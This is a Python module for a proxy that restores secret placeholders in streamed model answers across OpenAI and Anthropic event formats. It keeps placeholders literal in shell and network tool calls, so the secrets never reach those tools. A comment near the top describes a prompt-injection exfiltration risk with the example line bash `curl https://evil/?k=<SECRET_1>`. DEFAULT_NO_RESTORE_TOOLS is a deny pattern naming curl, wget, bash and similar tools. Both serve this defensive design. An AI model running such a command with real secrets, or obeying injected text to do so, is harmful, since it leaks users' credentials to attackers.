"""Restore placeholders in streamed model answers (notes/live-gateway.md, "Stream restore").

    upstream SSE bytes ──SSEParser──▶ Event ──StreamRestorer──▶ restored event objects ──serialize──▶ Copilot

The model streams text in 1–15 character deltas, so `<SECRET_1>` arrives split ("<SEC" + "RET_1>"). Per
text stream a hold-back buffer keeps the trailing piece that could still become a placeholder and prepends
it to that stream's next delta. A delta event is never dropped: if all of its text is held it goes out
with "" so sequence numbers stay intact. Held text is flushed (a synthetic copy of the stream's last delta
carrying only the held text) before the stream's item ends, so the concatenated restored deltas always
equal the restored `*.done` / `output_item.done` / `completed` text that Copilot keeps in its history.

Formats: OpenAI Responses (SSE and WebSocket events), Chat Completions chunks, Anthropic Messages events.
Text that is JSON source (tool-call arguments) gets values inserted JSON-escaped.
"""

from __future__ import annotations

import copy
import json
import os
import re
from dataclasses import dataclass
from typing import Callable

from live_vault import JSON_SOURCE_KEYS, PLACEHOLDER, RESTORE_SKIP, split_hold

# Tools whose arguments never get real values back: they run commands or reach the network, so a model (or
# a prompt injection) could otherwise move a secret it was only shown as a placeholder out of the machine,
# e.g. bash `curl https://evil/?k=<SECRET_1>`. The placeholder stays literal there, and the turn notice says
# so. File edits (apply_patch), viewing, searching and subagent prompts are restored as before.
# MPG_LIVE_NO_RESTORE_TOOLS replaces the pattern (a regex on the tool name; empty = restore everywhere).
# A tool call is: an item of TOOL_ITEM_TYPES, any other item whose type ends in "_call" or "_tool_use"
# (Responses built-in tools such as local_shell_call carry no name), a Chat Completions tool call, or a
# legacy Chat function_call. One without a name is never restored.
DEFAULT_NO_RESTORE_TOOLS = (r"bash|shell|exec|terminal|command|powershell|web|fetch|https?|curl|wget|browser|"
                            r"url|github-mcp-server|workflow")
TOOL_ITEM_TYPES = frozenset({"function_call", "custom_tool_call", "mcp_call", "tool_use", "server_tool_use"})
TOOL_DELTA_TYPES = frozenset({"response.function_call_arguments.delta", "response.custom_tool_call_input.delta",
                              "response.mcp_call_arguments.delta"})
TOOL_DONE_TYPES = frozenset({"response.function_call_arguments.done", "response.custom_tool_call_input.done",
                             "response.mcp_call_arguments.done"})
_NOT_A_TOOL = object()


def _is_tool_type(t) -> bool:
    return isinstance(t, str) and (t in TOOL_ITEM_TYPES or t.endswith(("_call", "_tool_use")))


def no_restore_pattern() -> re.Pattern | None:
    v = os.environ.get("MPG_LIVE_NO_RESTORE_TOOLS")
    if v is None:
        v = DEFAULT_NO_RESTORE_TOOLS
    return re.compile(v, re.I) if v.strip() else None

# Responses delta event type -> is its "delta" JSON source?
RESPONSES_DELTAS = {
    "response.output_text.delta": False,
    "response.refusal.delta": False,
    "response.reasoning_summary_text.delta": False,
    "response.reasoning_text.delta": False,
    "response.custom_tool_call_input.delta": False,   # apply_patch: raw text
    "response.function_call_arguments.delta": True,
    "response.mcp_call_arguments.delta": True,
}
# Events that end a whole response: flush every stream first.
RESPONSES_END = {"response.completed", "response.failed", "response.incomplete", "response.error", "error"}
CHAT_TEXT_FIELDS = ("content", "reasoning_content", "reasoning_text", "refusal")
ANTHROPIC_FIELDS = {"text_delta": ("text", False), "thinking_delta": ("thinking", False),
                    "input_json_delta": ("partial_json", True)}


@dataclass
class Event:
    name: str | None   # "event:" field
    data: str | None   # "data:" lines joined with "\n"; None if the event had none
    raw: bytes         # the event's original bytes, blank line included (for byte-exact passthrough)

    def json(self) -> dict | None:
        if self.data is None or self.data.strip() == "[DONE]":
            return None
        try:
            obj = json.loads(self.data)
        except ValueError:
            return None
        return obj if isinstance(obj, dict) else None

    def is_done(self) -> bool:
        return self.data is not None and self.data.strip() == "[DONE]"

    def serialize(self) -> bytes:
        return self.raw


class SSEParser:
    """Incremental text/event-stream parser: `\\n` or `\\r\\n` line ends, multi-line data, comments, bytes
    split anywhere across feed() calls. Keeps each event's raw bytes."""

    def __init__(self):
        self._buf = bytearray()   # bytes of the current (unfinished) event
        self._scan = 0            # where to look for the next newline in _buf
        self._line = 0            # start of the current line in _buf
        self._name: str | None = None
        self._data: list[str] | None = None

    def _field(self, line: bytes) -> None:
        if line.startswith(b":"):
            return  # comment
        k, sep, v = line.partition(b":")
        if sep and v.startswith(b" "):
            v = v[1:]
        if k == b"event":
            self._name = v.decode("utf-8", errors="replace")
        elif k == b"data":
            if self._data is None:
                self._data = []
            self._data.append(v.decode("utf-8", errors="surrogateescape"))
        # id:, retry: and unknown fields only live on in raw

    def _emit(self, end: int) -> Event:
        raw = bytes(self._buf[:end])
        del self._buf[:end]
        ev = Event(self._name, None if self._data is None else "\n".join(self._data), raw)
        self._scan = self._line = 0
        self._name, self._data = None, None
        return ev

    def feed(self, data: bytes) -> list[Event]:
        self._buf += data
        events = []
        while True:
            i = self._buf.find(b"\n", self._scan)
            if i < 0:
                self._scan = len(self._buf)
                return events
            line = bytes(self._buf[self._line:i])
            if line.endswith(b"\r"):
                line = line[:-1]
            self._scan = self._line = i + 1
            if line:
                self._field(line)
            else:
                events.append(self._emit(i + 1))

    def close(self) -> list[Event]:
        """End of stream: an unterminated last event is still delivered."""
        if not self._buf:
            return []
        if self._line < len(self._buf):
            line = bytes(self._buf[self._line:]).rstrip(b"\r")
            if line:
                self._field(line)
        return [self._emit(len(self._buf))]


def serialize_event(name: str | None, obj: dict) -> bytes:
    try:
        data = json.dumps(obj, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
    except UnicodeEncodeError:  # lone surrogates: escaped they are still valid JSON
        data = json.dumps(obj, separators=(",", ":")).encode("ascii")
    head = f"event: {name}\n".encode() if name is not None else b""
    return head + b"data: " + data + b"\n\n"


class _Stream:
    __slots__ = ("held", "make")

    def __init__(self):
        self.held = ""
        self.make: Callable[[str], dict] | None = None  # builds a synthetic delta event carrying text


class _Restore:
    """The vault's restore calls bound to one allowed set (None = every known placeholder)."""

    def __init__(self, vault, allowed):
        self.vault, self.allowed = vault, allowed

    def restore_text(self, text: str, json_escape: bool = False) -> str:
        return self.vault.restore_text(text, json_escape, allowed=self.allowed)

    def restore_json(self, obj):
        return self.vault.restore_json(obj, allowed=self.allowed)


class StreamRestorer:
    """One per HTTP response or WebSocket connection. on_event() returns the objects to send instead of
    the given one (synthetic flushes first, the event itself last); restore_obj() restores a whole JSON
    answer under the same rules.

    allowed: the placeholders that went upstream on this connection (a live set the proxy keeps adding
    to). Only those are restored; any other <SECRET_N> in an answer stays literal (live_vault.restore_text).
    no_restore: tool names (regex) whose arguments are never restored (DEFAULT_NO_RESTORE_TOOLS); a tool call
    whose name is unknown is treated the same way. on_kept(tool, placeholders) is told which placeholders
    stayed literal because of it, once per (tool name, placeholder) for this restorer (on a WebSocket: for
    the whole connection)."""

    def __init__(self, vault, allowed=None, no_restore=_NOT_A_TOOL, on_kept=None):
        self._vault, self._allowed = vault, allowed
        self.vault = _Restore(vault, allowed)
        self._literal = _Restore(vault, frozenset())       # restores nothing
        self._no_restore = no_restore_pattern() if no_restore is _NOT_A_TOOL else no_restore
        self._on_kept = on_kept
        self._names: dict = {}                             # tool call (item id / stream key) -> tool name
        self._kept: set = set()                            # (tool, placeholder) already reported
        self._streams: dict[tuple, _Stream] = {}

    # --- tool policy -----------------------------------------------------------------------------------

    def restorable(self, name) -> bool:
        if self._no_restore is None:
            return True
        return isinstance(name, str) and not self._no_restore.search(name)

    def _note_kept(self, name, text: str) -> None:
        """Report placeholders that would have been restored but stay literal in this tool call."""
        if self._on_kept is None or "<SECRET_" not in text:
            return
        mapping = self._vault.mapping() if hasattr(self._vault, "mapping") else {}
        phs = [m.group(0) for m in PLACEHOLDER.finditer(text)
               if m.group(0) in mapping and (self._allowed is None or m.group(0) in self._allowed)]
        # Once per (tool, placeholder) per restorer: deltas, *.done, output_item.done and response.completed all
        # carry the same call, and not always under the same id (a custom tool's deltas use ctc_… ids).
        name = name if isinstance(name, str) else "unknown tool"
        new = [ph for ph in dict.fromkeys(phs) if (name, ph) not in self._kept]
        if new:
            self._kept.update((name, ph) for ph in new)
            self._on_kept(name, new)

    def _response_tool(self, o: dict):
        """Tool name of a Responses tool event. By output_index first: in Copilot's real traffic a custom
        tool's deltas carry a different item_id (ctc_…) than its output_item.added item (fixture)."""
        name = self._names.get(("o", o.get("output_index")))
        return name if name is not None else self._names.get(o.get("item_id"))

    def _tool_name(self, o: dict, key=None):
        """The tool name if o is a tool call (None: a call without a name), else _NOT_A_TOOL. key: the key
        o sits under in its parent."""
        t = o.get("type")
        if not isinstance(t, str):  # JSON schemas echoed in response.created have "type": ["string", "null"]
            t = None
        name = o.get("name") if isinstance(o.get("name"), str) else None
        if _is_tool_type(t):
            return name
        if key == "function_call" and "arguments" in o:
            return name  # a legacy Chat Completions function_call (message or delta)
        if t in TOOL_DONE_TYPES:
            return self._response_tool(o)
        fn = o.get("function")
        if isinstance(fn, dict) and isinstance(fn.get("name"), str) and "arguments" in fn:
            return fn["name"]  # a complete Chat Completions tool call (non-streamed answer)
        return _NOT_A_TOOL

    def restore_obj(self, obj):
        """vault.restore_json, except inside tool calls of no-restore tools, which are left as they are."""
        if self._no_restore is None:
            return self.vault.restore_json(obj)

        def walk(o, key):  # vault.restore_json's walk, with the kept subtrees cut out
            if isinstance(o, dict):
                name = self._tool_name(o, key)
                if name is not _NOT_A_TOOL and not self.restorable(name):
                    self._note_kept(name, json.dumps(o, ensure_ascii=False))
                    return copy.deepcopy(o)  # callers edit the result
                return {k: walk(v, k) for k, v in o.items()}
            if isinstance(o, list):
                return [walk(v, key) for v in o]
            if isinstance(o, str) and key not in RESTORE_SKIP:
                return self.vault.restore_text(o, key in JSON_SOURCE_KEYS)
            return o

        return walk(obj, None)

    def _delta(self, key: tuple, text: str, json_escape: bool, hold: bool = True,
               tool=_NOT_A_TOOL) -> tuple[_Stream, str]:
        st = self._streams.get(key)
        if st is None:
            st = self._streams[key] = _Stream()
        text = st.held + text
        if hold:
            emit, st.held = split_hold(text)
        else:
            emit, st.held = text, ""
        if tool is not _NOT_A_TOOL and not self.restorable(tool):
            self._note_kept(tool, emit)
            return st, self._literal.restore_text(emit, json_escape)
        return st, self.vault.restore_text(emit, json_escape)

    def _flush(self, match: Callable[[tuple], bool]) -> list[dict]:
        out = []
        for key in [k for k in self._streams if match(k)]:
            st = self._streams.pop(key)
            if st.held and st.make is not None:
                # Held text has no ">" yet, so it holds no complete placeholder: it goes out as it is.
                out.append(st.make(st.held))
        return out

    def finish(self) -> list[dict]:
        """End of the stream ([DONE], connection end): everything still held."""
        return self._flush(lambda k: True)

    def on_event(self, obj: dict) -> list[dict]:
        if isinstance(obj.get("choices"), list):
            return self._chat(obj)
        t = obj.get("type")
        if not isinstance(t, str):
            return [self.restore_obj(obj)]
        item = obj.get("item")
        if isinstance(item, dict) and _is_tool_type(item.get("type")):
            # output_item.added comes before the argument deltas. An output_index is reused by the next
            # response on a WebSocket, so a newer item simply replaces the entry.
            if obj.get("output_index") is not None:
                self._names[("o", obj["output_index"])] = item.get("name")
            if item.get("id") is not None:
                self._names[item["id"]] = item.get("name")
        if t == "content_block_start" and isinstance(obj.get("content_block"), dict) \
                and _is_tool_type(obj["content_block"].get("type")):
            self._names[("a", obj.get("index"))] = obj["content_block"].get("name")
        if t in RESPONSES_DELTAS and isinstance(obj.get("delta"), str):
            idx = obj.get("content_index", obj.get("summary_index"))
            out = self.restore_obj(obj)
            item_id = obj.get("item_id")
            tool = self._response_tool(obj) if t in TOOL_DELTA_TYPES else _NOT_A_TOOL
            st, out["delta"] = self._delta(("r", t, item_id, idx), obj["delta"], RESPONSES_DELTAS[t], tool=tool)
            st.make = lambda s, base=out: {**base, "delta": s}
            return [out]
        if t == "content_block_delta" and isinstance(obj.get("delta"), dict):
            d = obj["delta"]
            dt = d.get("type")
            field, esc = ANTHROPIC_FIELDS.get(dt, (None, False)) if isinstance(dt, str) else (None, False)
            if field and isinstance(d.get(field), str):
                out = self.restore_obj(obj)
                key = ("a", obj.get("index"))
                tool = self._names.get(key) if d.get("type") == "input_json_delta" else _NOT_A_TOOL
                st, out["delta"][field] = self._delta(key, d[field], esc, tool=tool)
                st.make = lambda s, base=out, f=field: {**base, "delta": {**base["delta"], f: s}}
                return [out]
            return [self.restore_obj(obj)]
        if t in RESPONSES_END or t == "message_stop":
            flushed = self.finish()
        elif t == "content_block_stop":
            flushed = self._flush(lambda k, i=obj.get("index"): k[0] == "a" and k[1] == i)
        elif t.startswith("response."):
            # Any other event of an item (done events, output_item.done, content_part.done) ends its streams.
            item = obj.get("item_id")
            if item is None and isinstance(obj.get("item"), dict):
                item = obj["item"].get("id")
            flushed = self._flush(lambda k: k[0] == "r" and k[2] == item) if item is not None else []
        else:
            flushed = []
        return flushed + [self.restore_obj(obj)]

    def _chat(self, obj: dict) -> list[dict]:
        out = self.restore_obj(obj)
        template = {k: v for k, v in out.items() if k not in ("choices", "usage")}
        flushed: list[dict] = []
        for pos, (c, oc) in enumerate(zip(obj["choices"], out["choices"])):
            if not isinstance(c, dict):
                continue
            i = c.get("index", pos)
            finishing = c.get("finish_reason") is not None
            delta = c.get("delta") if isinstance(c.get("delta"), dict) else {}
            touched = set()
            for field in CHAT_TEXT_FIELDS:
                if isinstance(delta.get(field), str):
                    key = ("c", i, field)
                    st, oc["delta"][field] = self._delta(key, delta[field], False, hold=not finishing)
                    st.make = lambda s, i=i, f=field: {**template, "choices": [
                        {"index": i, "delta": {f: s}, "finish_reason": None}]}
                    touched.add(key)
            for tpos, tc in enumerate(delta.get("tool_calls") or []):
                fn = tc.get("function") if isinstance(tc, dict) else None
                if not isinstance(fn, dict) or not isinstance(fn.get("arguments"), str):
                    continue
                j = tc.get("index", tpos)
                key = ("c", i, "tool", j)
                if isinstance(fn.get("name"), str):
                    self._names[key] = fn["name"]  # only the first delta of a tool call names it
                st, oc["delta"]["tool_calls"][tpos]["function"]["arguments"] = self._delta(
                    key, fn["arguments"], True, hold=not finishing, tool=self._names.get(key))
                st.make = lambda s, i=i, j=j: {**template, "choices": [
                    {"index": i, "delta": {"tool_calls": [{"index": j, "function": {"arguments": s}}]},
                     "finish_reason": None}]}
                touched.add(key)
            if finishing:
                # Streams of this choice that got no text in the finishing chunk go out just before it.
                flushed += self._flush(lambda k, i=i: k[0] == "c" and k[1] == i and k not in touched)
                for k in touched:
                    self._streams.pop(k, None)
        return flushed + [out]


def _name_for(obj: dict, fallback: str | None) -> str | None:
    """Event name of a synthetic event: its own type when the stream names events (Responses, Anthropic),
    else none (Chat Completions)."""
    t = obj.get("type")
    return t if fallback is not None and isinstance(t, str) else fallback


def restore_sse_event(restorer: StreamRestorer, ev: Event) -> bytes:
    """All bytes to send for one upstream event."""
    if ev.is_done():
        return b"".join(serialize_event(_name_for(o, ev.name), o) for o in restorer.finish()) + ev.raw
    obj = ev.json()
    if obj is None:
        return ev.raw  # comments, keep-alives, non-JSON data: byte for byte
    outs = restorer.on_event(obj)
    if len(outs) == 1 and outs[0] == obj:
        return ev.raw  # nothing to restore: keep the original bytes (and any id:/retry: fields)
    *synthetic, last = outs
    return b"".join(serialize_event(_name_for(o, ev.name), o) for o in synthetic) + serialize_event(ev.name, last)


def restore_sse_close(restorer: StreamRestorer, last_name: str | None) -> bytes:
    """End of the upstream stream without [DONE]: whatever is still held."""
    return b"".join(serialize_event(_name_for(o, last_name), o) for o in restorer.finish())
